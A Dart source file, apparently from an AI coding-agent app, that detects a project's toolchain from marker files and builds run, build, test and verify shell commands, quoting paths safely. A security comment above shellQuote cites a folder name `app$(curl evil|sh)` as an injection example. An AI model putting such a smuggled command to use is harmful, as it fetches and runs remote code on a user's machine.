import 'dart:io';

import 'tool_env.dart';

/// The language/stack a project is built with. Detection is by marker file —
/// the same convention every toolchain already uses. `unknown` folders are
/// not projects: the scanner skips them, the agent falls back to generic
/// behavior.
enum ProjectKind {
  flutter,
  dart,
  node,
  python,
  java,
  cpp,
  asm,
  go,
  rust,
  blood,

  /// Un sito statico: index.html, niente toolchain di build.
  web,

  /// «Qualsiasi cosa»: una cartella che l'utente considera un progetto —
  /// riconoscibile dal suo .git o dal .brainiac che l'app semina — senza un
  /// toolchain. Appunti, configurazioni, un repo di soli documenti.
  generic,
  unknown,
}

extension ProjectKindX on ProjectKind {
  /// Short uppercase badge for HUD chips.
  String get label => switch (this) {
    ProjectKind.flutter => 'FLUTTER',
    ProjectKind.dart => 'DART',
    ProjectKind.node => 'NODE',
    ProjectKind.python => 'PYTHON',
    ProjectKind.java => 'JAVA',
    ProjectKind.cpp => 'C/C++',
    ProjectKind.asm => 'ASM x86',
    ProjectKind.go => 'GO',
    ProjectKind.rust => 'RUST',
    ProjectKind.blood => 'BLOOD',
    ProjectKind.web => 'WEB',
    ProjectKind.generic => 'GENERICO',
    ProjectKind.unknown => '—',
  };

  /// The name in a sentence («Mi aspettavo un progetto Rust»), where [label]
  /// is the badge shouting.
  String get displayName => switch (this) {
    ProjectKind.flutter => 'Flutter',
    ProjectKind.dart => 'Dart',
    ProjectKind.node => 'Node',
    ProjectKind.python => 'Python',
    ProjectKind.java => 'Java',
    ProjectKind.cpp => 'C/C++',
    ProjectKind.asm => 'Assembly',
    ProjectKind.go => 'Go',
    ProjectKind.rust => 'Rust',
    ProjectKind.blood => 'Blood',
    ProjectKind.web => 'Web',
    ProjectKind.generic => 'Generico',
    ProjectKind.unknown => 'sconosciuto',
  };
}

/// Marker files that identify each kind, in detection priority order.
/// A pubspec wins over a package.json (Flutter web projects carry both);
/// asm wins over a bare Makefile (an asm project usually has one).
const kindMarkers = <(ProjectKind, String)>[
  (ProjectKind.dart, 'pubspec.yaml'), // flutter refined by content below
  (ProjectKind.node, 'package.json'),
  (ProjectKind.java, 'pom.xml'),
  (ProjectKind.java, 'build.gradle'),
  (ProjectKind.java, 'build.gradle.kts'),
  (ProjectKind.go, 'go.mod'),
  (ProjectKind.rust, 'Cargo.toml'),
  (ProjectKind.blood, 'package.blood'),
  (ProjectKind.blood, 'workspace.blood'),
  (ProjectKind.python, 'pyproject.toml'),
  (ProjectKind.python, 'requirements.txt'),
  (ProjectKind.python, 'setup.py'),
  (ProjectKind.cpp, 'CMakeLists.txt'),
  (ProjectKind.cpp, 'Makefile'),
];

/// Pure detection from a directory listing — the testable core. [files] are
/// the entry NAMES directly inside the project folder.
ProjectKind detectKindFromListing(
  Iterable<String> files, {
  required bool pubspecHasFlutter,
}) {
  final names = files.toSet();
  // Assembly sources trump a plain Makefile: the Makefile just drives nasm.
  final hasAsm = names.any((f) => f.endsWith('.asm') || f.endsWith('.s'));
  for (final (kind, marker) in kindMarkers) {
    if (!names.contains(marker)) continue;
    if (kind == ProjectKind.dart) {
      return pubspecHasFlutter ? ProjectKind.flutter : ProjectKind.dart;
    }
    if (kind == ProjectKind.cpp && hasAsm) return ProjectKind.asm;
    return kind;
  }
  if (hasAsm) return ProjectKind.asm;
  // Un sito statico: index.html senza nessun manifest di toolchain.
  if (names.contains('index.html')) return ProjectKind.web;
  // «Qualsiasi cosa»: se c'è un .git, o il .brainiac che quest'app semina,
  // la cartella è un progetto per chi ci lavora — anche senza toolchain.
  // Prima queste cartelle erano invisibili nella plancia.
  if (names.contains('.git') || names.contains('.brainiac')) {
    return ProjectKind.generic;
  }
  return ProjectKind.unknown;
}

/// Detects the kind of the project at [path] by reading the real directory.
ProjectKind detectProjectKind(String path) {
  try {
    final dir = Directory(path);
    if (!dir.existsSync()) return ProjectKind.unknown;
    final names = <String>[
      for (final e in dir.listSync(followLinks: false))
        e.uri.pathSegments.where((s) => s.isNotEmpty).last,
    ];
    var hasFlutter = false;
    if (names.contains('pubspec.yaml')) {
      try {
        hasFlutter = RegExp(
          r'^\s*flutter\s*:',
          multiLine: true,
        ).hasMatch(File('$path/pubspec.yaml').readAsStringSync());
      } catch (_) {}
    }
    return detectKindFromListing(names, pubspecHasFlutter: hasFlutter);
  } catch (_) {
    return ProjectKind.unknown;
  }
}

/// Wraps [value] in POSIX single quotes, escaping any embedded quote.
///
/// SECURITY: project paths reach these commands from the workspace scanner
/// AND from the agent (which can create folders with write_file). Double
/// quotes are NOT enough — inside them `$(...)`, backticks and `\` still
/// expand, so a folder named `app\$(curl evil|sh)` would EXECUTE on Run or
/// verify. Single quotes make the path inert.
String shellQuote(String value) => "'${value.replaceAll("'", r"'\''")}'";

/// The run/build/test shell commands of one project kind. Null = the action
/// does not apply (the UI hides the button, the agent gets an honest message).
class ProjectCommands {
  final String? run;
  final String? build;
  final String? test;

  const ProjectCommands({this.run, this.build, this.test});
}

/// Shell commands per kind, built for the project console (streamed, `exec`
/// where the process should replace the shell so Stop kills it).
///
/// [exists] is injectable for tests; defaults to a real file check inside
/// [projectPath].
ProjectCommands commandsForKind(
  ProjectKind kind,
  String projectPath, {
  bool Function(String relativePath)? exists,
}) {
  final has = exists ?? (rel) => File('$projectPath/$rel').existsSync();
  final cd = 'cd ${shellQuote(projectPath)}';
  switch (kind) {
    case ProjectKind.flutter:
      return ProjectCommands(
        run: '$cd && exec flutter run -d linux',
        build: '$cd && exec flutter build linux',
        test: '$cd && exec flutter test',
      );
    case ProjectKind.dart:
      return ProjectCommands(
        run: '$cd && exec dart run',
        build: '$cd && exec dart pub get',
        test: '$cd && exec dart test',
      );
    case ProjectKind.node:
      return ProjectCommands(
        run: '$cd && npm install --no-audit --no-fund && exec npm start',
        build: '$cd && exec npm install --no-audit --no-fund',
        test: '$cd && exec npm test',
      );
    case ProjectKind.python:
      final entry = has('main.py')
          ? 'main.py'
          : has('app.py')
          ? 'app.py'
          : null;
      return ProjectCommands(
        run: entry == null ? null : '$cd && exec python3 $entry',
        build: has('requirements.txt')
            ? '$cd && exec pip install -r requirements.txt'
            : null,
        // pytest when installed, else the standard library's unittest:
        // `python3 -m pytest` alone failed every project on a machine
        // without pytest. The `exec`s mean pytest's own exit code stands.
        test: '$cd && $kPythonTestCommand',
      );
    case ProjectKind.java:
      final gradle =
          has('gradlew') || has('build.gradle') || has('build.gradle.kts');
      return gradle
          ? ProjectCommands(
              run: '$cd && exec ./gradlew run',
              build: '$cd && exec ./gradlew build',
              test: '$cd && exec ./gradlew test',
            )
          : ProjectCommands(
              run: '$cd && exec mvn -q compile exec:java',
              build: '$cd && exec mvn -q package',
              test: '$cd && exec mvn -q test',
            );
    case ProjectKind.cpp:
      if (has('CMakeLists.txt')) {
        return ProjectCommands(
          run:
              '$cd && cmake -B build -DCMAKE_BUILD_TYPE=Debug && '
              'cmake --build build && '
              r'exec ./build/"$(basename "$PWD")"',
          build: '$cd && cmake -B build && exec cmake --build build',
          test:
              '$cd && cmake -B build && cmake --build build && '
              'exec ctest --test-dir build --output-on-failure',
        );
      }
      return ProjectCommands(
        run:
            '$cd && make && '
            r'exec ./"$(basename "$PWD")"',
        build: '$cd && exec make',
        test: null,
      );
    case ProjectKind.asm:
      // x86 via NASM (64-bit ELF): assemble the first .asm, link, run. For
      // real-mode 8086 work an emulator is the honest path — documented in
      // the project docs, not faked here.
      return ProjectCommands(
        run:
            '$cd && mkdir -p build && '
            'src=\$(ls *.asm *.s 2>/dev/null | head -1) && '
            'nasm -f elf64 "\$src" -o build/out.o && '
            'ld build/out.o -o build/out && exec ./build/out',
        build:
            '$cd && mkdir -p build && '
            'src=\$(ls *.asm *.s 2>/dev/null | head -1) && '
            'nasm -f elf64 "\$src" -o build/out.o && '
            'exec ld build/out.o -o build/out',
        test: null,
      );
    case ProjectKind.go:
      return ProjectCommands(
        run: '$cd && exec go run .',
        build: '$cd && exec go build ./...',
        test: '$cd && exec go test ./...',
      );
    case ProjectKind.rust:
      return ProjectCommands(
        run: '$cd && exec cargo run',
        build: '$cd && exec cargo build',
        test: '$cd && exec cargo test',
      );
    case ProjectKind.blood:
      return ProjectCommands(
        run: '$cd && exec blood run',
        build: '$cd && exec blood build',
        test: '$cd && exec blood test',
      );
    case ProjectKind.web:
      // Un sito statico si serve, non si compila: l'URL compare in console
      // e Stop uccide il server. python3 c'è su questa macchina per tutto
      // il resto (whisper, metriche), quindi non è una dipendenza nuova.
      return ProjectCommands(run: '$cd && exec python3 -m http.server 8788');
    case ProjectKind.generic:
    case ProjectKind.unknown:
      return const ProjectCommands();
  }
}

/// The check of a Blood project: types and ownership, advice, tests.
const bloodVerify = 'blood check && blood lint && blood test';

/// The check a Rust project is held to: format, clippy as errors, tests.
/// The Rust recipes use it as their `verify`.
const rustVerify =
    'cargo fmt --check && cargo clippy --all-targets --quiet -- -D warnings '
    '&& cargo test --quiet';

/// The check of a Rust project on a machine without clippy or rustfmt: both
/// are separate packages (`rust-clippy`, `rustfmt` on apt, components on
/// rustup), so a cargo without them fails [rustVerify] on «no such command»
/// before it looks at one line of the code.
const rustVerifyFallback = 'cargo test';

/// What the Rust check IS on this machine: [rustVerify] when `cargo clippy`
/// and `cargo fmt` both work, [rustVerifyFallback] when either does not.
/// The one answer the kind's verify and every detected Rust stack share, so
/// they never disagree.
String currentRustVerify() =>
    CargoChecks.available ? rustVerify : rustVerifyFallback;

/// Whether `cargo clippy` and `cargo fmt` both work here, asked of the real
/// cargo on the PATH the app's own commands run with ([toolEnv]).
///
/// The answer is needed synchronously — a project screen rebuilds with it —
/// so it is read from a short-lived cache: one probe per half minute at
/// most, and only when a Rust project asks. The half minute is how long it
/// takes the app to notice a tool installed from the wizard.
class CargoChecks {
  CargoChecks._();

  static bool Function() _probe = probeCargoChecks;
  static DateTime Function() _now = DateTime.now;
  static ({bool ok, DateTime at})? _last;

  /// How long an answer is kept.
  static const keep = Duration(seconds: 30);

  static bool get available {
    final now = _now();
    final last = _last;
    if (last != null && now.difference(last.at) < keep) return last.ok;
    final ok = _probe();
    _last = (ok: ok, at: now);
    return ok;
  }

  /// Swaps the probe (and the clock) for a test; without arguments, puts the
  /// real ones back. Either way the kept answer is dropped.
  static void useProbe([bool Function()? probe, DateTime Function()? now]) {
    _probe = probe ?? probeCargoChecks;
    _now = now ?? DateTime.now;
    _last = null;
  }
}

/// Runs `cargo clippy --version` and `cargo fmt --version` and says whether
/// both succeed. [env] is the environment to start from (the process's by
/// default), extended with [toolEnv]'s folders.
///
/// Through coreutils' `timeout`: the answer is waited for on the UI thread,
/// and a rustup that tries to fetch a toolchain must not freeze the app. A
/// cargo that ignores SIGTERM is killed (SIGKILL, `-k 2`) two seconds after
/// the 5 s limit, so the wait ends. Run from the temp folder, so a
/// `rust-toolchain.toml` of whatever folder the app was launched from does
/// not decide the toolchain. A missing cargo, a missing `timeout` or a
/// timeout all answer no.
bool probeCargoChecks({Map<String, String>? env}) {
  final environment = toolEnv(base: env);
  bool works(String subcommand) {
    try {
      return Process.runSync(
            'timeout',
            ['-k', '2', '5', 'cargo', subcommand, '--version'],
            environment: environment,
            includeParentEnvironment: false,
            workingDirectory: Directory.systemTemp.path,
          ).exitCode ==
          0;
    } catch (_) {
      return false;
    }
  }

  return works('clippy') && works('fmt');
}

/// The command the agent's `verify` gate runs for [kind], or null when the
/// kind has no meaningful automated check (asm, unknown).
///
/// Takes the RAW project path and quotes it exactly once — callers must not
/// pre-quote (that produced `cd ''path''`, which only worked by accident and
/// corrupted any path containing an apostrophe).
/// Python tests: pytest when it can be imported, otherwise unittest from
/// the standard library. Each branch `exec`s, so its exit code is final.
const kPythonTestCommand =
    "if python3 -c 'import pytest' 2>/dev/null; "
    'then exec python3 -m pytest -q; '
    'else exec python3 -m unittest discover -v; fi';

String? verifyCommandForKind(ProjectKind kind, String projectPath) {
  final quotedPath = shellQuote(projectPath);
  return switch (kind) {
    // Un sito statico e un progetto generico non hanno un gate: meglio un
    // null onesto (il verify dice «UNVERIFIED») che un comando inventato.
    ProjectKind.web => null,
    ProjectKind.generic => null,
    ProjectKind.flutter => 'cd $quotedPath && flutter analyze && flutter test',
    ProjectKind.dart => 'cd $quotedPath && dart analyze && dart test',
    ProjectKind.node => 'cd $quotedPath && npm test',
    ProjectKind.python => 'cd $quotedPath && $kPythonTestCommand',
    ProjectKind.java => 'cd $quotedPath && (./gradlew test || mvn -q test)',
    ProjectKind.cpp =>
      'cd $quotedPath && cmake -B build && cmake --build build && '
          'ctest --test-dir build --output-on-failure',
    ProjectKind.go => 'cd $quotedPath && go vet ./... && go test ./...',
    ProjectKind.rust => 'cd $quotedPath && ${currentRustVerify()}',
    ProjectKind.blood => 'cd $quotedPath && $bloodVerify',
    ProjectKind.asm || ProjectKind.unknown => null,
  };
}

/// What `verify` runs for [kind], in words for the agent's prompt — so a
/// Go project isn't told its gate is «flutter analyze + flutter test».
/// Null when the kind has no automated check (verify reports UNVERIFIED).
String? verifyDescriptionForKind(ProjectKind kind) => switch (kind) {
  ProjectKind.flutter => 'flutter analyze + flutter test',
  ProjectKind.dart => 'dart analyze + dart test',
  ProjectKind.node => 'npm test',
  ProjectKind.python => 'pytest, or unittest when pytest is missing',
  ProjectKind.java => 'gradle/maven test',
  ProjectKind.cpp => 'cmake build + ctest',
  ProjectKind.go => 'go vet + go test',
  // The command itself, as a manifest's verify is when the prompt quotes it.
  ProjectKind.rust => currentRustVerify(),
  ProjectKind.blood => bloodVerify,
  ProjectKind.web ||
  ProjectKind.generic ||
  ProjectKind.asm ||
  ProjectKind.unknown => null,
};
